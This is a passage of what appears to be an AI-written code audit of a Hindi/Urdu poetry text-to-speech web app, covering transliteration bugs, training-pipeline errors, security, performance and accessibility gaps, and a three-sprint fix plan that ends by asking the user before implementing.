- **Root Cause:**
  1. `assert_native_recitation_script` (`talaffuz_tutor.py:554-562`) returns early whenever `latin_ratio <= max_latin_ratio` (`0.05`), **without checking whether the text matches `native_target`** (`"urdu"` vs `"hindi"`). Thus Devanagari passed to an Urdu agent (or Urdu Nastaliq passed to Hindi/Kavya) passes straight through unconverted, and <=5% stray Roman tokens slip into TTS unblocked. Notably `VEENA_URDU_DEVANAGARI_MAP` (`phonetic_trainer.py:931-992`) maps words like `"ज़िक्र": "zikr"`, `"नज़र": "nazar"`, `"राज़": "raaz"`, `"मोहताज": "मोह्-taaj"` — raw ASCII/mixed strings that pass whenever poem length keeps `latin_ratio <= 0.05`.
  2. `talaffuz_tutor.py:543-544, 575-603` unshields pause/SSML markup tags (`[breath]`, `<sad>`) BEFORE `apply_pronunciation_memory`, `convert_script`, `DEFAULT_CLEANER.clean` (which strips `[`, `]`, `<`, `>`), and `map_hinglish_to_dotted_devanagari`.
  3. `_resolve_agent_routing` (`talaffuz_tutor.py:422-425`) swallows `ValueError` from `resolve_voice_info` and silently defaults arbitrary unknown IDs to `"edge_tts"` / `"devanagari"`.
- **Impact:** Voice script mismatches, garbled `[breath]` tags converted to Devanagari, and occasional raw ASCII pronunciation strings reaching Indian TTS.
- **Exact Fix:** Verify dominant Indic script (`_HAS_UR_RE` vs `_HAS_DEV_RE`) inside `assert_native_recitation_script` even when `latin_ratio == 0.0`, keep markup shielded until after `DEFAULT_CLEANER.clean` + Hinglish conversion, and convert the 18+ ASCII/mixed targets in `phonetic_trainer.py:931-992` to pure NFC Dotted Devanagari.

#### **P1-10: Broken `MVSUMEM{idx}X` Memory Shield & `"mixed"` Script Contextual Bypass**
- **Pillar:** 2 — Core Domain & Linguistic Guardrails
- **Location:** `backend/contextual_transliterator.py:1158-1210, 1170-1172`; `backend/services/script_converter.py:564, 581`
- **Root Cause:**
  1. `contextual_transliterator.py:1158` builds memory shield sentinels using digits (`tag = f"MVSUMEM{idx}X"`), but line `L1199` splits lines with `re.split(r"([A-Za-z']+)", norm_ln)`, breaking `"MVSUMEM0X"` into `"MVSUMEM"`, `"0"`, `"X"`. Line `L1207` (`piece.startswith("MVSUMEM") and piece.endswith("X")`) can **never match**, so shielded user pronunciation rules get corrupted/transliterated.
  2. Line `L1172` repeats `L1171` without `poem_has_hinglish`, forcing English lines without `_ENGLISH_GRAMMAR_ANCHORS` into Hinglish conversion. Meanwhile `script_converter.py:564` runs `transliterate_couplet_contextual` ONLY when `source_script == "hinglish"`, bypassing Pass 1/2 `confusable_pairs.json` disambiguation on `"mixed"` inputs, and returns `ctx_text` without user memory applied (`mem_text` goes only to `memory_tts_preview` at `L592`).
- **Impact:** Saved pronunciation-memory terms inside Hinglish conversion break instead of staying protected, and mixed Hindi/Hinglish poems lose contextual disambiguation.
- **Exact Fix:** Replace `"MVSUMEM{idx}X"` with an alphabetic or PUA sentinel that is never split by `re.split(r"([A-Za-z']+)", ...)`, remove duplicate `L1172` condition, and invoke contextual disambiguation for `"mixed"` source scripts in `script_converter.py:564`.

#### **P1-11: `daily_web_trainer.py` Drops 100% of Urdu Documents, Corrupts `"urdu"` Fields & Lacks Atomic Eval Rollback**
- **Pillar:** 2 — Core Domain & Linguistic Guardrails
- **Location:** `scripts/daily_web_trainer.py:66, 341-434, 614-621`
- **Root Cause:**
  1. `_load_confusable_targets()` returns `(by_hi, by_ur)` (`L341`), but `by_ur` is never used; `L367` extracts only `re.findall(r"[\u0900-\u097F]+", raw_hi)`, silently dropping 100% of Urdu documents (`fetch_wikisource_literary_pages("ur")`).
  2. `L423` writes `"urdu": bucket["urdu"] or t_hi`, storing **Devanagari** under `"urdu"` when an Urdu form is missing; `MIN_CONSENSUS_SOURCES = 1` (`L66`) and `L428` (`if cnt >= min_count:`) ignore distinct source count, allowing a single document repeating a phrase 3x to auto-promote.
  3. `L614` persists `candidate_store` to disk BEFORE calling `eval_fn()` (`L617`), with no `try/except/finally` rollback if `eval_fn()` raises an exception.
- **Impact:** Daily self-training learns zero n-grams from Urdu sources, contaminates Urdu n-gram entries with Devanagari strings, and risks leaving unverified candidate stores on disk if evaluation crashes.
- **Exact Fix:** Tokenize Urdu lines cleanly via `by_ur`, require `len(bucket["sources"]) >= 2` and a separate non-empty Urdu check (never copying `t_hi` into `"urdu"`), and evaluate `candidate_store` in memory before committing to disk (with `try/except` rollback guaranteed).

---

## 3. Medium & Low Findings (`P2` & `P3`)

### Medium (`P2`)
- **`P2-1` (Pillar 1 — Missing Rate Limiting, Explicit CORS & Media Ownership Auth):**
  - `main.py:142-144, 1148-1159, 1644, 1772, 2768-2795`: No rate limiting on expensive TTS/FFmpeg/online-lookup routes (`POST /api/tts/synthesize`, `/api/sample`, `/api/tutor/self-learn`, `/api/training/run-daily`), no `CORSMiddleware` allowlist (`mehfilvoicestudio.com`), and `/static/output/` + `/exports/` + `/api/download/{filename}` serve all users' rendered MP3/MP4s with no ownership check when local staging is active. *Fix:* Add Redis/in-memory token-bucket middleware (`slowapi` or ASGI limiter), explicit `CORSMiddleware`, and short-TTL signed URLs or owner-verified downloads.
- **`P2-2` (Pillar 3 — Render-Blocking Tailwind JIT CDN, Blanket `no-store` Cache & Process-Local Audio Cache):**
  - `static/index.html:24, 27`; `main.py:132-139`; `backend/tts_engine.py:723`: `<script src="https://cdn.tailwindcss.com"></script>` blocks initial HTML parsing and compiles utility CSS in the browser on every load; 9 font families load eagerly without prebuilt CSS; `add_no_cache_headers` forces `Cache-Control: no-cache, no-store` on all `/static/` files despite `?v=` query strings; `_SYNTH_AUDIO_CACHE` (`64` entries) lives per serverless worker RAM instead of external storage/R2. *Fix:* Compile static Tailwind CSS (`static/tailwind.built.css`) during build, trim unused Google Font weights (`Inter`/`Space Grotesk` if unused), enable `public, max-age=31536000, immutable` on `?v=`-versioned static assets, and keep `no-store` only on `/`.
- **`P2-3` (Pillar 4 — `39` Icon/Short Buttons Missing `aria-label` & Sub-10px Utility Micro-Labels):**
  - `static/index.html:72, 82, 143, 653, 668, 709, 760, 776, 844, 859`: `39` buttons with emoji/single-glyph text (`👤`, `🔄`, `✕`, `▶`, `★`, etc.) lack explicit `aria-label`, and multiple tick/caption spans drop to `text-[8px]`–`text-[9px]`. *Fix:* Add descriptive `aria-label`s across all `39` buttons and raise readable utility text floors to `10px–11px`.
- **`P2-4` (Pillar 5 — Missing SEO Discovery Files & Social Meta Schema):**
  - `static/index.html:1-54`; verified missing `static/robots.txt` and `static/sitemap.xml`: Missing `<meta name="description">`, `<link rel="canonical" href="https://mehfilvoicestudio.com/">`, OpenGraph (`og:title`, `og:description`, `og:image`), Twitter Card tags, `application/ld+json` `WebApplication` schema, `/robots.txt`, and `/sitemap.xml`. *Fix:* Serve `/robots.txt` and `/sitemap.xml` routes in `main.py` and populate canonical/OG/JSON-LD tags in `static/index.html`.
- **`P2-5` (Pillar 2 — Stale TTS/Preview Cache Collisions & `load_voices_from_cache()` `KeyError`):**
  - `backend/voice_registry.py:843-869, 1074-1101`; `backend/tts_engine.py:1555-1596`; `backend/emotion_engine.py:1341-1344`; `backend/rhythmic_learner.py:516-564`: `load_voices_from_cache()` indexes retired `"kabir_mehfil"` / `"meera_raat"` into `CURATED_POETIC_METADATA` and swallows `KeyError` on every call (`return None`), disabling warm registry caching; `sample_sher=True` writes to `sample_sher_{safe_name}_dry.mp3` colliding across emotions, while non-neutral clone previews return raw un-DSP'd base clips (`find_emotion_clone_clip`); `compute_tts_cache_key` omits `source_script`, `actual_voice`/`engine`, `reciter_style`, and `learned_voice_profiles` updates (`rhythmic_learner.py` omits `invalidate_tts_audio_cache()`). *Fix:* Remove retired IDs from `load_voices_from_cache()`, include `emotion`/`intensity`/`source_script`/`actual_voice` in preview filenames and `compute_tts_cache_key`, and invalidate `_SYNTH_AUDIO_CACHE` after profile tuning.

### Low / Hardening (`P3`)
- **`P3-1` (Pillar 1 — Ephemeral `_FALLBACK_STATE_KEY` & Query-String Meta Token):**
  - `backend/services/instagram_service.py:35, 55-56, 146-149, 222`: Uses per-process `os.urandom(24)` if both `META_APP_SECRET` and `SUPABASE_SERVICE_ROLE_KEY` are unset (breaks multi-worker OAuth state validation), and passes `access_token` in GET URL params rather than `Authorization: Bearer` header.
- **`P3-2` (Pillar 3 — Export `ResourceWarning` & Missing CI Lint/Static Gates):**
  - `backend/tts_engine.py:1780`, `main.py:1585`, `backend/voice_registry.py:1405`, `.github/workflows/daily-talaffuz-train.yml:39-42`: `pydub.AudioSegment.export(str(path), ...)` leaves unclosed file handles (`ResourceWarning: unclosed file <_io.BufferedRandom>` when exporting to path strings instead of explicit `with open(path, "wb") as f: seg.export(f, ...)`), and CI runs only two regression suites without `ruff`/`pyrefly`/`node --check`/full `unittest`.
- **`P3-3` (Pillar 4 — Instant Drawer Hide & Modal Focus/Trap Gaps):**
  - `static/app.js:3578-3619, 7759-7812`, `static/index.html:1101`: `#recitationModal` lacks `role="dialog" aria-modal="true"`, neither modal nor `#studioSlideOverDrawer` traps focus or restores opener focus on close, and `closeStudioSlideDrawer()` adds `.hidden` on the same tick as removing `.is-open`, skipping the `250ms` close slide animation.

---

## 4. Prioritized 3-Sprint Remediation Plan

### Sprint 1 — Before Public Launch (All `P0` Blockers)
1. **Lock Down Supabase RLS & Privileges (`P0-1`, `P0-4`):** Revoke table-wide `UPDATE` on `profiles`, grant `UPDATE (full_name)` only + add `trg_guard_profile_billing` trigger; revoke direct `authenticated` access to `social_accounts` (`access_token`) and encrypt tokens at rest.
2. **Enforce Authoritative Billing Verification (`P0-2`, `P0-5`):** Update `verify_and_credit_razorpay()` to fetch and validate Razorpay Order/Payment `amount`, `status`, and `notes.user_id`/`notes.package_id`; force watermark on unauthenticated / free `/api/export/reel` requests and require auth + role checks on `/api/voices/upload`, `/api/phonetics/*`, `/api/training/*`, `/api/jay/*`.
3. **Eliminate XSS & Client URL Spoofing (`P0-3`, `P0-4`):** HTML/JSON escape `/api/auth/meta/callback`, restrict `postMessage` to `window.location.origin`, and restrict client-supplied `media_url` in `/api/instagram/publish` to `R2_PUBLIC_URL`.

### Sprint 2 — Stabilization (All `P1` Fixes + Regression Tests)
1. **Fix Broken Kalam Slide-Over Drawer & Legal/Compliance (`P1-1`, `P1-8`):** Fix `/api/content/starter-scripts` URL & cache sharing; ship `/privacy`, `/terms`, `/refund-policy`, Meta `POST /api/auth/meta/data-deletion`, and HTTP security headers (`CSP`, `HSTS`, `X-Content-Type-Options`, `Referrer-Policy`).
2. **Fix Payment Edge Cases & Fail-Safe Auth (`P1-2`, `P1-3`):** Enforce Dodo webhook timestamp windows & cycle-scoped idempotency keys; refund credits on `/api/export/reel` and `/api/media/stage-card` errors; gate hybrid local demo mode strictly behind `ALLOW_LOCAL_HYBRID_DEV=1` (disabled when `VERCEL=1`).
3. **Domain Guardrails, Pipeline Purity & Serverless Alignment (`P1-4`, `P1-5`, `P1-9`, `P1-10`, `P1-11`):** Remove `"ाज"` from `-आज़` bank in `QAFYA_WORD_BANKS`; tighten `assert_native_recitation_script` native-target & markup checks + convert ASCII entries in `phonetic_trainer.py`; fix `MVSUMEM{idx}X` sentinel & `"mixed"` bypass in `contextual_transliterator.py`/`script_converter.py`; fix Urdu token extraction, consensus check, and pre-eval rollback in `daily_web_trainer.py`; lock `Kavya` `neutral` against coalescing/bias/`loudnorm` and make clone fallbacks gender-aware.
4. **Async/Timeout & WCAG 2.1 AA Remediation (`P1-6`, `P1-7`):** Wrap blocking HTTP/FFmpeg routes with `asyncio.to_thread`, add FFmpeg timeouts + `try/finally` temp cleanups, stop auto Reel prewarm on every recitation, convert Instagram Reel polling to async status check (`<= 60s` Vercel safe), fix dark slash-opacity/emerald/red & `dastangoi-ivory` contrast tokens, fix `.folio-frame`/`#broadcastDeckWrapper` stacking traps, and enforce `44px` mobile hit targets.
5. **Add Regression Tests:** Add unit tests covering RLS/billing tamper attempts, XSS escaping on `/api/auth/meta/callback`, Qafiya *nuqta* separation, `MVSUMEM` shield preservation, credit refunds, and security headers.

### Sprint 3 — Hardening & Polish (`P2` & `P3`)
1. Replace Tailwind JIT CDN with compiled static CSS + optimize Google Fonts weights + fix `/static/` long-lived caching (`P2-2`), plus fix `load_voices_from_cache()` & preview/TTS cache keys (`P2-5`).
2. Add rate limiting, CORS origin policy, `aria-label` sweep (`39` buttons), `robots.txt` / `sitemap.xml` / OG / JSON-LD tags (`P2-1`, `P2-3`, `P2-4`).
3. Close audio export file streams explicitly, add dialog focus trapping/restoration & drawer close transition, and wire `ruff` + full `unittest` into GitHub Actions (`P3-1`–`P3-3`).

---

**Next Step:** Would you like me to proceed with implementing **Sprint 1** (`P0` security & billing fixes) now?
